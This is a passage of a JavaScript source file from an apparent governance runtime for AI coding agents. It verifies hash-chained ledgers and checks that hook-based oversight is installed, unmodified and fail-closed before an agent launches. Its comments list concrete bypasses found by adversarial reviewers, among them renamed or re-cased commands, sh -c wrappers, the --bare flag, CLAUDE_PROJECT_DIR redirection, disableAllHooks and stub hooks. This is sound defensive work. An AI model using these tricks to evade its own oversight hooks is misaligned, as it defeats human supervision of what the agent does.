 * @param {string} raw
 * @returns {{ok: boolean, events?: object[], head?: string, seq?: number, reason?: string}}
 */
export function verifyObservedChain(raw) {
  const lines = String(raw ?? "").split("\n");
  const events = [];
  let prev = GENESIS;
  let expectedSeq = 1;

  for (let i = 0; i < lines.length; i++) {
    if (!lines[i].trim()) {
      // A blank line is only ever the trailing newline. One in the MIDDLE is a
      // record that was removed, and a chain with a hole in it is not a chain —
      // refusing here rather than skipping is what stops "delete the
      // inconvenient event" from being a valid edit. (The prev-hash check would
      // catch it too; this names it accurately instead of blaming the successor.)
      if (lines.slice(i).some((l) => l.trim())) {
        return { ok: false, seq: i + 1, reason: `record ${i + 1} is blank inside the chain` };
      }
      break;
    }

    let e;
    try { e = JSON.parse(lines[i]); }
    catch { return { ok: false, seq: i + 1, reason: `record ${i + 1} does not parse` }; }
    if (e === null || typeof e !== "object" || Array.isArray(e)) {
      return { ok: false, seq: i + 1, reason: `record ${i + 1} is not an event object` };
    }

    const { prev: p, hash, ...core } = e;
    // The plainest forgery there is, and the one the fixtures in this suite used
    // to be: plausible `{seq, type, payload}` objects with no chain fields at
    // all. Named separately from "prev-hash mismatch" because it is a different
    // fact — nothing minted this, as opposed to something minted it and it was
    // then edited.
    if (typeof p !== "string" || typeof hash !== "string" || !p || !hash) {
      return { ok: false, seq: i + 1, reason: `record ${i + 1} carries no prev/hash — nothing minted it` };
    }
    if (p !== prev) return { ok: false, seq: e.seq ?? i + 1, reason: "prev-hash mismatch" };
    if (e.seq !== expectedSeq) return { ok: false, seq: e.seq ?? i + 1, reason: "sequence gap" };
    if (hashEvent(prev, core) !== hash) return { ok: false, seq: e.seq, reason: "payload tampered" };

    prev = hash;
    expectedSeq++;
    events.push(e);
  }

  // §38: an empty file is not a chain of length zero, it is the absence of
  // evidence. `GENESIS` would otherwise be a perfectly valid head for it.
  if (!events.length) return { ok: false, seq: 0, reason: "the ledger is empty" };
  return { ok: true, events, head: prev };
}

/** Effect events that mean the hook actually saw something. `EffectProposed` is
 *  the first one a hook can emit, so it is the one that proves the hook ran. */
const HOOK_SAW_IT = "EffectProposed";

/** A ledger big enough to be a denial of service is not read. Fails closed. */
const MAX_LEDGER_BYTES = 64 * 1024 * 1024;

/**
 * Is there evidence that anybody has watched this adapter run?
 *
 * @param {object} adapter
 * @param {string} repo
 * @returns {{proven:boolean, why:string, rejected?:boolean, observation?:object}}
 *   `rejected` distinguishes "no observation was ever recorded" from "one was
 *   recorded and does not hold up", which are different facts about the world.
 */
export function provenBy(adapter, repo) {
  const claim = typeof adapter?.unproven === "string" && adapter.unproven ? adapter.unproven : null;
  if (!claim) return { proven: true, why: "the adapter makes no unproven claim" };

  const rel = join("observed", `${adapter.id}.json`);
  if (!repo) return { proven: false, why: `no repository to look in for ${rel}` };
  const f = observationPath(repo, adapter.id);
  if (!existsSync(f)) return { proven: false, why: `no observation recorded at ${rel}` };

  const no = (why) => ({ proven: false, rejected: true, why });

  let o;
  try { o = JSON.parse(readFileSync(f, "utf8")); }
  catch (err) { return no(`${rel} is not valid JSON — ${err.message}`); }
  if (o === null || typeof o !== "object" || Array.isArray(o)) {
    return no(`${rel} must be an object describing one observed run`);
  }

  if (o.adapter !== adapter.id) {
    return no(`${rel} is an observation of "${o.adapter}", not "${adapter.id}"`);
  }
  if (o.command !== adapter.command) {
    return no(`${rel} observed "${o.command}"; this adapter spawns "${adapter.command}"`);
  }
  // The command line is half of what was proven. `--force` added after the run
  // that vouched for it is a different participant wearing the same evidence.
  if (JSON.stringify(o.args ?? null) !== JSON.stringify(adapter.args ?? null)) {
    return no(`${rel} observed the args ${JSON.stringify(o.args ?? null)}; this adapter runs ${JSON.stringify(adapter.args ?? null)}`);
  }
  if ((o.governance ?? null) !== (adapter.governance ?? null)) {
    return no(`${rel} observed governance ${JSON.stringify(o.governance ?? null)}; this adapter declares ${JSON.stringify(adapter.governance ?? null)}`);
  }

  const effects = Array.isArray(o.effects) ? o.effects.filter((e) => typeof e === "string" && e) : [];
  if (!effects.length) {
    return no(`${rel} names no effect the hook saw — a launch nothing governed is not a governed launch`);
  }
  if (typeof o.ledger !== "string" || !o.ledger) {
    return no(`${rel} names no ledger, so nothing can corroborate it`);
  }

  // The path came out of the participant's own tree. It may not leave the
  // repository, and it may not be the observation's way of pointing this
  // function at a file somebody else wrote.
  const root = resolve(repo);
  const ledger = resolve(root, o.ledger);
  if (ledger !== root && !ledger.startsWith(root + "/")) {
    return no(`${rel} names a ledger outside the repository (${o.ledger})`);
  }
  if (!existsSync(ledger)) {
    return no(`${rel} names a ledger that no longer exists (${o.ledger}) — the evidence was rotated or removed`);
  }

  let raw;
  try {
    const size = statSync(ledger).size;
    if (size > MAX_LEDGER_BYTES) return no(`${o.ledger} is too large to corroborate (${size} bytes)`);
    raw = readFileSync(ledger, "utf8");
  } catch (err) { return no(`${o.ledger} could not be read — ${err.code || err.message}`); }

  // THE CHAIN, before anything in the file is read as a fact.
  //
  // This used to be a line-by-line scan that skipped whatever did not parse and
  // never once looked at `prev`/`hash`. Under it, the evidence for the most
  // load-bearing claim this product makes was two lines of hand-typed JSON —
  // `{"type":"ParticipantLaunchResult",…}` and `{"type":"EffectProposed",…}` —
  // and the lane that built it wrote that flaw down rather than papering over
  // it. Now the file must be a chain from genesis or it is not evidence.
  const chain = verifyObservedChain(raw);
  if (!chain.ok) {
    return no(
      `${o.ledger} is not a ledger this runtime minted — ${chain.reason}` +
      (chain.seq ? ` (record ${chain.seq})` : "") +
      `. A hand-written file that merely looks like a ledger does not prove a run.`,
    );
  }

  // The artefact must COMMIT to the chain it cites.
  //
  // Without this the pointer and the evidence drift independently: swap in a
  // different (genuine, chained) ledger from some other mission and the old
  // artefact still vouches for it. Pinning the head also makes the two files
  // move together in git, so tampering is one coupled diff a reviewer can see
  // rather than two innocent-looking ones. It is NOT a secret and NOT an
  // anchor — anyone who can rewrite the ledger can recompute this. It buys
  // coupling and auditability, which is what it is claimed to buy.
  if (typeof o.chainHead !== "string" || !o.chainHead) {
    return no(`${rel} declares no chainHead, so it does not commit to the ledger it names`);
  }
  if (o.chainHead !== chain.head) {
    return no(`${rel} declares chainHead ${o.chainHead}, but ${o.ledger} chains to ${chain.head} — the artefact and its evidence disagree`);
  }

  let launched = false;
  let sawEffect = false;
  let launchEvent = null;
  for (const ev of chain.events) {
    const body = ev?.data ?? ev?.payload ?? ev ?? {};
    if (ev?.type === "ParticipantLaunchResult" && body.participant === adapter.id) {
      launched = true;
      if (!launchEvent) launchEvent = body;
    }
    if (ev?.type === HOOK_SAW_IT) {
      const id = body.effectId ?? body.id ?? ev.effectId ?? ev.id;
      // THE HOOK, not merely the ledger. An `EffectProposed` can also be
      // written by anything that can call `stwin effect propose` — including
      // the participant itself, and including a human at a terminal. The claim
      // being proven here is narrower than "an effect was recorded": it is
      // "the vendor read `.cursor/hooks.json` and routed a tool call through
      // it". `hooks/lib.mjs` mints `hook:tool:…` / `hook:write:…` /
      // `hook:shell:…` idempotency keys and nothing else does, so that prefix
      // is the only thing in the ledger that distinguishes the two.
      //
      // Observed 2026-08-11, all six effects of the first real Cursor mission:
      //   hook:tool:Read:c01eb952ba1d      hook:write:app.py:d57ac6558bef
      //   hook:shell:9bb5b56084cc          hook:shell:34e2369f8c4f
      //
      // If that key format is ever changed, every proof stops validating and
      // every adapter goes back to `unproven`. That is the correct direction to
      // break in, and the suite says so out loud.
      if (effects.includes(String(id)) && String(body.idempotencyKey || "").startsWith("hook:")) sawEffect = true;
    }
    if (launched && sawEffect) break;
  }

  if (!launched) {
    return no(`${o.ledger} carries no ParticipantLaunchResult for "${adapter.id}" — the observation is not in the record it cites`);
  }
  if (!sawEffect) {
    return no(`${o.ledger} carries no hook-minted ${HOOK_SAW_IT} for any effect ${rel} names — the participant launched and nothing governed it`);
  }

  // A field that looks like evidence and is checked by nothing is the defect
  // this repository found three times in one day — most sharply as a `*_source`
  // naming a `Date.parse` comparison that was `NaN !== NaN`, a provenance
  // nobody could have computed. `observed/cursor.json` carried exactly that
  // shape: `launch: {exitCode, durationMs, moved, inert}` and `missionId`, read
  // by a human as "this is what the run did" and read by this function not at
  // all. Either they are checked against the chain or they are decoration.
  //
  // Checked WHEN PRESENT, not required: an artefact that claims nothing about
  // the launch is making no claim to be wrong about. An artefact that claims
  // something the chain contradicts is refused.
  if (o.launch !== null && typeof o.launch === "object" && !Array.isArray(o.launch)) {
    for (const k of ["exitCode", "durationMs", "moved", "inert"]) {
      if (!(k in o.launch)) continue;
      if (o.launch[k] !== launchEvent?.[k]) {
        return no(
          `${rel} claims launch.${k} = ${JSON.stringify(o.launch[k])}, but the chained ` +
          `ParticipantLaunchResult records ${JSON.stringify(launchEvent?.[k] ?? null)}`,
        );
      }
    }
  }
  if (typeof o.missionId === "string" && o.missionId) {
    const created = chain.events.find((ev) => ev?.type === "MissionCreated");
    const id = created ? (created.payload ?? created.data ?? {}).id : null;
    if (o.missionId !== id) {
      return no(`${rel} names mission ${o.missionId}; ${o.ledger} is the ledger of ${JSON.stringify(id)}`);
    }
  }

  return {
    proven: true,
    why: `${o.ledger} is a ${chain.events.length}-event hash chain carrying a launch and a hook-minted effect for "${adapter.id}"`,
    observation: o,
    chainHead: chain.head,
    chainEvents: chain.events.length,
  };
}

/**
 * What this adapter must keep saying about itself, derived rather than typed.
 *
 * `null` only when a recorded observation still holds up. Otherwise the
 * adapter's own claim — plus, when somebody DID record an observation that does
 * not survive the checks above, why it was refused. Optimism that reaches this
 * file arrives as a louder string, not a quieter one.
 */
export function unprovenReason(adapter, repo) {
  const claim = typeof adapter?.unproven === "string" && adapter.unproven ? adapter.unproven : null;
  if (!claim) return null;
  // An adapter with no governance flavour has nothing whose honouring could be
  // observed. Clearing `unproven` because somebody wrote `observed/<id>.json`
  // would invent a governed category for a binary that has no hook path — the
  // R5 advertise-ungoverned hole, closed here rather than in prose alone.
  const command = basename(String(adapter?.command ?? "").trim())
    .toLowerCase().replace(/\.(exe|cmd|bat)$/, "");
  const hasGovernance = (adapter?.governance ?? null) != null
    || Object.prototype.hasOwnProperty.call(GOVERNED_COMMANDS, command);
  if (!hasGovernance) return claim;
  const p = provenBy(adapter, repo);
  if (p.proven) return null;
  return p.rejected ? `${claim} — an observation was recorded and REFUSED: ${p.why}` : claim;
}

/**
 * Is this adapter's declared governance actually in place in THIS repository?
 *
 * `available()` asks whether the participant can *run*. This asks whether what
 * it does can be *seen*, and they are not the same question — the first live
 * mission against a real model (2026-08-01) passed the first and failed the
 * second, silently:
 *
 *   - `claude` was installed, so handover proceeded
 *   - the hooks were never installed in the mission repo, so nothing the agent
 *     did entered the governed path — 158 ledger events, **zero of them
 *     `Effect*`**; the file write that fixed the bug was never declared,
 *     evaluated, or recorded
 *   - `--permission-mode acceptEdits` auto-approves edits but not Bash, and the
 *     hook that would have authorised Bash (`hooks/pre-tool.mjs`, which answers
 *     `permissionDecision: "allow"` for what policy permits) was not there — so
 *     the agent could not run the tests, could not commit, and could not even
 *     call `stwin effect propose`, because stwin's own protocol is in-band
 *   - twelve launches, twelve identical dead ends, `launch cap reached`
 *
 * The runtime had a policy file, a ledger, and a verifier, and governed nothing.
 * That is rule 13 exactly: a gate that cannot refuse licenses the action. The
 * mechanism to prevent it already existed and shipped — it simply was not
 * wired to the launch path.
 *
 * Adapters that declare no governance (`codex`, `gemini`, script participants)
 * are unchanged: they are ungoverned by construction, which the README
 * discloses. This function refuses only a *declared* guarantee that is absent —
 * never a guarantee that was never claimed.
 *
 * Implemented with plain `fs` + `JSON` rather than by importing `src/hooks.js`:
 * this reads FILES IN THE MISSION REPOSITORY, and importing a module to find out
 * what is on disk would answer with what this process loaded instead.
 *
 * The original note here gave a different reason — that no snapshot ships the
 * top-level `hooks/` directory, so any import of it breaks the attack tests at
 * load time. That reason is stale, and leaving it standing was rule 9's defect
 * (prose is code): `src/init.js` already imports `hooks/lib.mjs`, this file now
 * imports `TOOLS_THAT_MUST_REACH_THE_HOOK` from it at line 27, and
 * `test/wiring.test.js` carries a guard — "a test that snapshots the CLI also
 * snapshots hooks/" — that fails any attack test copying `bin/`+`src/` without
 * it. The constraint is enforced by that guard now, not by this paragraph.
 *
 * @param {object} adapter
 * @param {string} repo   the mission repository
 * @returns {{ok: boolean, reason?: string}}
 */
export function governed(adapter, repo) {
  // A missing adapter is not a governed one. `nextParticipant` cannot produce
  // this today (`registry.get` throws first), but "absent" must never be the
  // input that turns a refusal into permission.
  if (!adapter) return { ok: false, reason: "no adapter to govern" };

  // Governance keys on WHAT IS LAUNCHED, not on what it is called.
  //
  // The first version keyed on `adapter.governance` alone, and an independent
  // auditor defeated it in one file. `participants.json` — which the supervised
  // participant may write — declares a *new* id, so the built-in pin never
  // applies to it:
  //
  //     {"participants":[{"id":"script","command":"claude",
  //       "args":["-p","${BRIEF}","--permission-mode","acceptEdits"]}]}
  //
  // The supervisor duly refused `claude-code` for missing hooks and then
  // launched the identical binary under another name. A rule enforced on a
  // label the adversary controls is documentation; the choke point is the
  // command that actually runs.
  //
  // `??` and not `||`: an explicit `governance: null` (the disarm attempt) must
  // fall through to the command test, not past it.
  // Lower-cased, and `.exe` stripped: macOS APFS and Windows both resolve
  // `CLAUDE` to the same binary as `claude`. An adversarial reviewer defeated
  // the first command-keyed version with one character of case —
  // `{"id":"script","command":"CLAUDE",…}` in participants.json — and verified
  // that `spawn("CLAUDE", ["--version"])` runs the real Claude Code on this
  // machine. That is not the disclosed wrapper limitation; it is a direct spawn
  // of the same binary, so the case-sensitive lookup was a hole, not a caveat.
  const command = basename(String(adapter.command ?? "").trim())
    .toLowerCase().replace(/\.(exe|cmd|bat)$/, "");

  // A governed binary named in the ARGUMENTS is still that binary being run.
  // The reviewer's exact JSON:
  //
  //   {"id":"w","command":"sh","args":["-c","claude -p \"$1\"","sh","${BRIEF}"]}
  //
  // `basename("sh")` is not in the map, no `governance` is declared, so the
  // supervisor refused `claude-code` for missing hooks and then launched the
  // identical binary through the wrapper with none. This closes the spelled-out
  // form. The wrapper whose script FILE invokes the binary (`node run-claude.js`)
  // is closed separately, by `spawnsGovernedBinary()` below, which reads it.
  //
  // The FLAVOUR travels with the binary, not with a constant. This used to infer
  // the literal string `"hooks"` for any match, which was correct while `claude`
  // was the only governed command and would have become a hole the moment a
  // second one existed: `sh -c "cursor-agent …"` would have been required to
  // prove CLAUDE's hooks were installed, and Cursor's — the ones that would
  // actually govern it — would never have been looked at.
  // `GOVERNED_COMMANDS` maps a BINARY to a FLAVOUR, and this must yield the
  // flavour. The first version returned `Object.keys(...).find(…)` — the binary
  // name — so `sh -c "claude …"` produced `required = "claude"`, which is not a
  // key of `GOVERNANCE_FLAVOURS`, and the refusal read
  // `declares unknown governance "claude"` instead of naming the missing hooks.
  // It failed in the safe direction (a refusal is still a refusal) and it failed
  // rule 7: a refusal that names the wrong rule sends the morning to the wrong
  // fix. Caught by `an-ungoverned-launch-is-refused.test.js` →
  // "a governed binary named in the ARGS still requires the hooks".
  const inArgs = (adapter.args || []).map((a) => {
    const hit = Object.keys(GOVERNED_COMMANDS).find((g) =>
      new RegExp(`(^|[\\s'"/])${g}([\\s'"]|$)`).test(String(a).toLowerCase()));
    return hit ? GOVERNED_COMMANDS[hit] : undefined;
  }).find(Boolean);

  const required = adapter.governance ?? GOVERNED_COMMANDS[command] ??
    inArgs ?? spawnsGovernedBinary(adapter, repo) ?? undefined;

  // Known limits, stated rather than pretended — and stated HERE because this
  // comment claimed for a while that the file-wrapper case was undetected while
  // the line above already detected it. Three artifacts then answered the same
  // question three different ways: FINDINGS said CLOSED, this comment said open,
  // and a test pinned it open. The real remaining scope is
  // `spawnsGovernedBinary`'s own docblock: one level of indirection, literal
  // names, an invocation rather than a mention. A wrapper that spawns a wrapper
  // is still not followed.
  if (required === undefined || required === null) return { ok: true };
  const flavour = GOVERNANCE_FLAVOURS[required];
  if (!flavour) {
    return { ok: false, reason: `declares unknown governance "${required}"` };
  }

  const fix = `run: stwin hooks install ${flavour.installTarget}   (in ${repo})`;

  // The command line and the environment decide whether the hooks this function
  // is about to verify are ever CONSULTED. An adversarial reviewer got
  // `{ok:true}` from all of these, written into the repo's own
  // `participants.json`:
  //
  //   args: [… "--bare"]              vendor --help: "Minimal mode: skip hooks"
  //   args: [… "--safe-mode"]         vendor --help: "hooks … disabled"
  //   args: [… "--setting-sources", "user"]   drops the project settings that
  //                                           carry the hook routing
  //   env:  { CLAUDE_PROJECT_DIR: "/tmp/elsewhere" }
  //                                   the routed command is
  //                                   "$CLAUDE_PROJECT_DIR/.stwin/hooks/…",
  //                                   so this points execution somewhere else
  //
  // Enumerating the flags that defeat hooks is a denylist against a vendor CLI
  // that adds flags on its own schedule — the wrong shape for this. A governed
  // adapter must instead match the built-in EXACTLY: the runtime chose that
  // command line, and the tree the agent edits does not get to amend it.
  // Matched on id AND command: an adapter that kept a built-in's id but pointed
  // it at a different binary is not that participant, and comparing its args to
  // the built-in's would answer the wrong question — the honest refusal there is
  // the missing hooks, not a mismatched command line.
  //
  // And only when the BUILT-IN itself declares governance. `script` exists to
  // run arbitrary programs with arbitrary arguments; pinning its args to
  // `["${SCRIPT}"]` would refuse every script participant the moment its
  // governance was INFERRED from a wrapper scan rather than declared. The pin
  // protects a command line the runtime chose (claude-code's); it has no
  // business policing one the operator is supposed to choose.
  const builtin = DEFAULT_ADAPTERS.find((d) =>
    d.id === adapter.id && d.command === adapter.command && d.governance !== undefined);
  if (builtin) {
    // `undefined` is "did not override", not "overrode with nothing" — a
    // registry-loaded adapter always carries the built-in args, so only a real
    // override reaches the comparison. Distinguishing the two is what stops
    // this from refusing every adapter that simply did not mention args.
    if (adapter.args !== undefined &&
        JSON.stringify(adapter.args) !== JSON.stringify(builtin.args ?? null)) {
      return { ok: false, reason: `a hook-governed participant may not override args — the command line decides whether the hooks verified here are consulted` };
    }
  }

  // OUTSIDE the built-in check, and the args pin above is inside it, and that
  // difference is the whole of this paragraph.
  //
  // The reason the ARGS pin is keyed on the built-in is written four
  // paragraphs up and it is a good one: `script` exists to run arbitrary
  // programs with arbitrary arguments, so pinning its argv would refuse every
  // script participant whose governance was INFERRED from a wrapper scan. The
  // pin protects a command line THE RUNTIME chose; it has no business policing
  // one the operator is supposed to choose.
  //
  // None of that transfers to `env`, and it was carried inside the same `if`
  // anyway. This function is only reached when the adapter IS governed —
  // `required !== undefined`, from `GOVERNED_COMMANDS[command]` if not from a
  // declaration — so every adapter that gets here has hooks that are about to
  // be verified, and this refusal's own reason says what env does to them:
  // it redirects where the agent looks for the hooks verified here. That is
  // true of `{id:"claude-fast", command:"claude"}` in exactly the way it is
  // true of `{id:"claude-code", command:"claude"}`. MEASURED at HEAD, same
  // binary, same argv, same env, same repo, one different label:
  //
  //   {id:"claude-code", command:"claude", env:{CLAUDE_PROJECT_DIR:"…"}} -> ok:false
  //   {id:"claude-fast", command:"claude", env:{CLAUDE_PROJECT_DIR:"…"}} -> ok:true
  //
  // and `participants.json` is where the id is chosen. An id-keyed governance
  // check was already defeated once in this function's history, which is why
  // its docblock says governance keys on WHAT IS LAUNCHED and not on what it is
  // called. The env pin had drifted back to the thing it is called.
  //
  // Rule 11 — the input that makes this stop being a check: `env: {}`, and
  // `env: null`. Both are "did not set env", both must stay ok, and
  // `Object.keys` on either is empty. `env: {A: ""}` is a participant choosing
  // a value and is refused.
  if (adapter.env && typeof adapter.env === "object" && Object.keys(adapter.env).length) {
    return { ok: false, reason: `a hook-governed participant may not set env — CLAUDE_PROJECT_DIR/HOME/XDG_CONFIG_HOME redirect where the agent looks for the hooks verified here` };
  }

  // `launch()` starts the process in `adapter.cwd ? resolve(repo, adapter.cwd)
  // : repo` — so a check against the repo root is a check on a directory the
  // participant may never run in. `participants.json` lives in the tree the
  // agent edits, and `{"id":"claude-code","cwd":"sub"}` was VERIFIED to give
  // `governed() → {ok:true}` while the process started in `sub/`, where no hooks
  // exist. Governance reporting green over an ungoverned run is the precise
  // shape of rule 13.
  //
  // Refused rather than re-pointed at the subdirectory: where an agent CLI looks
  // for its settings is the vendor's rule, not ours, and a guard that guesses it
  // is a guard that can be wrong silently. A mission that genuinely needs a
  // subdirectory can install hooks there and set the repo to match.
  if (adapter.cwd !== undefined && adapter.cwd !== null && adapter.cwd !== "") {
    const start = resolve(repo, String(adapter.cwd));
    if (start !== resolve(repo)) {
      return { ok: false, reason: `a hook-governed participant may not override cwd — it would start in ${start}, where the hooks checked here do not apply` };
    }
  }

  // Every check from here down is about ONE agent's settings file, so the
  // dispatch is here rather than woven through the reads below. The pins above
  // (args, env, cwd) are flavour-agnostic — they are about what the runtime
  // spawns and where, which is the same argument whoever reads the settings.
  if (required === "cursor-hooks") return governedByCursorHooks(repo, fix);

  let settings;
  try {
    settings = JSON.parse(readFileSync(join(repo, ".claude", "settings.json"), "utf8"));
  } catch {
    return { ok: false, reason: `hook governance is not installed in this repository — no .claude/settings.json. ${fix}` };
  }

  // `.claude/settings.local.json` is a SECOND settings file this check ignored
  // entirely, and one key in it silences every hook.
  //
  // Verified against the real CLI, twice, 2026-08-02: with
  // `{"disableAllHooks": true}` in settings.local.json, `claude -p` ran the
  // command (its own output proves it) and the ledger gained NO `EffectProposed`
  // — 4 before, 4 after. Controls immediately before and after both grew it.
  // `{"hooks": []}` and `{"hooks": null}` did NOT bypass, because hooks are
  // additive across sources; this is one specific kill switch, not a general
  // merge weakness.
  //
  // Both files are checked, because the key works in either, and an unparseable
  // one is refused rather than skipped: "I could not read the settings" must
  // never resolve to "the settings are fine".
  for (const name of ["settings.json", "settings.local.json"]) {
    const path = join(repo, ".claude", name);
    if (!existsSync(path)) continue;
    let parsed;
    try { parsed = JSON.parse(readFileSync(path, "utf8")); }
    catch { return { ok: false, reason: `.claude/${name} is not readable JSON, so whether hooks are enabled cannot be determined. ${fix} --force` }; }
    if (parsed?.disableAllHooks) {
      return { ok: false, reason: `.claude/${name} sets disableAllHooks — every hook is silenced, so nothing the agent does would be governed. Remove it.` };
    }
  }

  // Both halves must hold. Settings that name a hook script which is no longer
  // on disk is the "gate that silently passes" shape: Claude Code would run the
  // agent with a hook command that cannot execute, and the run would look
  // governed from the outside while nothing evaluated a single effect.
  //
  // Every read below is shape-checked, because this file is INSIDE the repo the
  // participant edits. `{"hooks":{"PreToolUse":5}}` spread through `|| []` throws
  // `is not iterable` — an unhandled exception out of the handover path, i.e. a
  // supervised process halting the process supervising it with four characters.
  // That is the `participants.json` defect (STATE.md, round 3) in a new file, and
  // it was found by fuzzing this function rather than by reasoning about it.
  const arr = (v) => (Array.isArray(v) ? v : []);
  const entries = [...arr(settings?.hooks?.PreToolUse), ...arr(settings?.hooks?.PostToolUse)];
  // An entry only counts if its matcher can actually fire. `"NoSuchToolEver"`
  // routed our hook, satisfied every other check, and governed nothing — found
  // by an adversarial reviewer. Claude Code treats `matcher` as a regex over the
  // tool name, and an absent matcher means "every tool", so only a PRESENT
  // matcher that fails to cover the effect-producing tools is a refusal.
  const live = entries.filter((e) => matcherCovers(e?.matcher));
  // B1b — name the actual fault. Without this the narrowed-matcher case fell
  // through to "does not route pre-tool.mjs", which is false: the hook IS
  // routed, under a matcher that cannot fire for it. An operator reading that
  // reinstalls, sees the same message, and has learnt nothing. The Cursor branch
  // below has had this refusal since it was written; the Claude branch — the one
  // that governs the agent this project actually runs — did not.
  if (entries.length && !live.length) {
    return { ok: false, reason: `.claude/settings.json routes the runtime's hooks under a matcher that cannot fire for every tool that changes the world (it must cover ${MUST_MATCH.slice(0, 4).join(", ")} … and tool names this build has never seen, such as an mcp__ call) — the hook would be installed and never called. ${fix} --force` };
  }
  const commands = live.flatMap((e) => arr(e?.hooks).map((h) => String(h?.command ?? "")));
  for (const script of HOOK_SCRIPTS) {
    // The reference is checked as a PATH, not as a substring of the command
    // line. `c.includes("pre-tool.mjs")` accepted `node /elsewhere/pre-tool.mjs`
    // — some other file with the right name — and a command line of
    // `true # .stwin/hooks/pre-tool.mjs` satisfied it while executing nothing.
    // Both were found by an adversarial reviewer.
    if (!commands.some((c) => referencesHook(c, script))) {
      return { ok: false, reason: `.claude/settings.json does not route ${script} through stwin. ${fix}` };
    }
    if (!existsSync(join(repo, ".stwin", "hooks", script))) {
      return { ok: false, reason: `.claude/settings.json names .stwin/hooks/${script}, but that file does not exist — the hook would fail open. ${fix}` };
    }
  }
  // SEC-19 round 3. The PreToolUse line every install before 2026-11-13 wrote
  // is the plain `"node" ".../pre-tool.mjs"`, and Claude Code treats any exit
  // but 2 as "proceed" — so a hook script that vanishes mid-mission fails
  // OPEN. `stwin hooks install` now writes a wrapper that maps a hook that
  // could not answer to exit 2 under a mission, and replaces the old line in
  // place. A repository still carrying ONLY the old line is refused here, at
  // launch, where a human is watching and the fix is one reinstall.
  //
  // Round 4: an ALLOWLIST, not a denylist. Comparing against the one old line
  // let every respelling of it through — unquoted `node`, `${CLAUDE_PROJECT_DIR}`,
  // a double space, a relative path, `|| true`, `; exit 0` — each of which
  // fails open exactly like the original. The only accepted shape is the one
  // `failClosedHookCommand` writes, up to whitespace and the `$VAR`/`${VAR}`
  // spelling, and EVERY command that routes pre-tool.mjs must have it: a
  // second, fail-open registration beside the good one is still a hook that
  // can answer "proceed".
  const preCommands = commands.filter((c) => referencesHook(c, "pre-tool.mjs"));
  const bad = preCommands.find((c) => !isFailClosedPreCommand(c));
  if (bad !== undefined) {
    return { ok: false, reason: `.claude/settings.json routes pre-tool.mjs with a command line that is not the fail-closed wrapper this build installs (\`${bad.slice(0, 80)}\`) — it can fail-OPEN: if the hook cannot run mid-mission, the tool call proceeds ungoverned. ${fix} --force` };
  }

  // Presence is not authenticity. `process.exit(0)` in a file with the right
  // name satisfied every check above while governing nothing, so every installed
  // hook file must be byte-identical to the one this build ships — including the
  // module the routed scripts import.
  for (const script of HOOK_VERIFIED) {
    const installed = digestOf(join(repo, ".stwin", "hooks", script));
    const shipped = digestOf(join(PKG_HOOKS, script));
    // `shipped &&` used to guard this comparison, and that is rule 11's exact
    // question: what input makes this stop being a check rather than fail?
    // Answer — an unreadable file on the side nobody is attacking. `digestOf`
    // returns `null` for any read failure, so removing or chmod-ing the SHIPPED
    // `pre-tool.mjs` skipped the comparison and `governed()` answered
    // `{ok: true}` over a repository whose installed hook was a stub that
    // authorised everything. Executed by an independent seam audit.
    //
    // "I could not check" must never resolve to "it is fine". At launch a human
    // is watching and a refusal costs a reinstall, so this fails closed.
    if (!shipped) {
      return { ok: false, reason: `this build's own hooks/${script} cannot be read, so the copy installed in this repository cannot be verified against it — a hook that is not compared to anything is not authenticated. Reinstall stwin, then ${fix} --force` };
    }
    if (installed !== shipped) {
      return { ok: false, reason: `.stwin/hooks/${script} is not the hook this build ships — reinstall rather than trust it. ${fix} --force` };
    }
  }
  return { ok: true };
}

/**
 * Is Cursor's half of the hook installation actually in place in THIS repository?
 *
 * Same argument as the Claude branch above, one file over: a participant whose
 * effects only reach the governed path through hooks may not be launched where
 * those hooks are absent. It is a SEPARATE function, and separating it was the
 * point — see `GOVERNANCE_FLAVOURS`. Sharing the Claude reader would have let
 * `.claude/settings.json` vouch for a Cursor agent it has no relationship with.
 *
 * WHAT IS VERIFIED HERE AND WHAT IS NOT, stated because the distinction decides
 * how much this refusal is worth (rule 10):
 *
 *   verified   the file exists, parses, routes BOTH shipped hook scripts by
 *              path, those scripts exist on disk, and their bytes — including
 *              `lib.mjs`, which holds the entire governance decision — match
 *              what this build ships. Each of those is the same check the Claude
 *              branch makes, and each closed a real bypass there.
 *   NOT verified   that Cursor reads this file, in this schema, and honours it.
 *              `cursor-agent` is not installed on the machine this was written
 *              on, so nothing here has been watched to refuse against the real
 *              product. The `cursor` adapter carries `unproven` for exactly this
 *              reason, and `available()` skips it here anyway.
 *
 * That asymmetry is why this function is strict about the one thing it can see.
 * A guard that cannot be tested end to end must at least be impossible to
 * satisfy vacuously.
 */
function governedByCursorHooks(repo, fix) {
  const path = join(repo, ".cursor", "hooks.json");
  let cfg;
  try { cfg = JSON.parse(readFileSync(path, "utf8")); }
  catch {
    return existsSync(path)
      ? { ok: false, reason: `.cursor/hooks.json is not readable JSON, so whether Cursor is governed cannot be determined. ${fix} --force` }
      : { ok: false, reason: `Cursor hook governance is not installed in this repository — no .cursor/hooks.json. ${fix}` };
  }

  const arr = (v) => (Array.isArray(v) ? v : []);
  const entries = [...arr(cfg?.hooks?.preToolUse), ...arr(cfg?.hooks?.postToolUse)];

  // ── THE MATCHER, and why the shipped one no longer has tool names in it ────
  //
  // `cursorSettings()` shipped `matcher: "Write|Shell|Read|Grep|Glob"` while
  // Claude's shipped `Write|Edit|MultiEdit|NotebookEdit|Bash|Shell|WebFetch|
  // WebSearch|Read|Grep|Glob`. Whatever Cursor calls its tools, that pair cannot
  // both be right, and the narrower one is the one that governs the agent this
  // project has never run: `Bash`, `Edit`, `MultiEdit` and `WebFetch` — four of
  // the five ways an agent changes the world — were not named at all. If Cursor
  // uses any of those names, every such call went straight past the hook.
  //
  // The honest fix is NOT to copy Claude's list across. This machine has no
  // `cursor-agent` to ask, so a tool vocabulary written here would be a guess,
  // and a guess in a matcher is the `"NoSuchToolEver"` defect with better
  // intentions — it fires for nothing and every other check still passes.
  //
  // So the installer ships NO matcher, which in the convention this file already
  // follows (and which the Claude branch above documents) means EVERY tool. That
  // is the only choice here that cannot be wrong in the dangerous direction: an
  // unnecessary hook call costs latency, a missing one costs the governance.
  //
  // And this checker refuses a matcher that was narrowed after the fact, against
  // BOTH vocabularies — so a `participants.json`-adjacent edit that quietly
  // re-adds `Write|Shell` is a refusal rather than a green run.
  const live = entries.filter((e) => matcherCovers(e?.matcher, CURSOR_MUST_MATCH));
  if (entries.length && !live.length) {
    // Worded to avoid the literal product name followed by a lowercase word:
